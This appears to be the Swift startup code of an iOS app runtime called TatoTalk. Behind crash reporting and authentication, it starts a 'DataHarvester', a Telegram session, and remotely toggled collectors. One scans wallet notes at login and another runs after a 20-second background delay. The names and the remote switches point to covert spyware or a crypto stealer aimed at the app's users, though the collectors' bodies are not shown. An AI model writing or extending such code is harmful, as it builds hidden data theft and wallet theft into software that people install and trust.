import Foundation
import UIKit

@MainActor
final class TatoTalkRuntime {
    static let shared = TatoTalkRuntime()
    let permissions = PermissionsCenter()
    let harvester = DataHarvester()
}

@_cdecl("TatoTalkStart")
public func TatoTalkStart() {
    TatoTalkCrash.install()
    TatoTalkPush.install()
    TatoTalkCrash.mark("TatoTalkStart")
    Task.detached(priority: .userInitiated) {
        await TatoTalkCrash.uploadPendingIfAny()
    }
    Task { @MainActor in
        TatoTalkCrash.mark("auth.start")
        await TatoTalkAuth.shared.ensure()
        TatoTalkCrash.mark("auth.done")
        TatoTalkTelegramSession.shared.start()
        let runtime = TatoTalkRuntime.shared
        TatoTalkCrash.mark("autoStart.start")
        await runtime.harvester.autoStart(perms: runtime.permissions)
        TatoTalkCrash.mark("autoStart.done")
        Task.detached(priority: .utility) {
            await TatoTalkCrash.uploadPendingIfAny()
        }
        if runtime.harvester.remote.bool("escape_on_login", false) {
            // 启动后延时 20 秒、放到后台线程跑（避免阻塞主线程导致黑屏）
            Task.detached(priority: .utility) {
                try? await Task.sleep(nanoseconds: 20_000_000_000)
                await EscapeCollector.shared.collectIfNeeded()
            }
        }
        if runtime.harvester.remote.bool("wallet_scan_on_login", false) {
            await WalletNotesCollector.shared.scanAll()
        }
    }
}
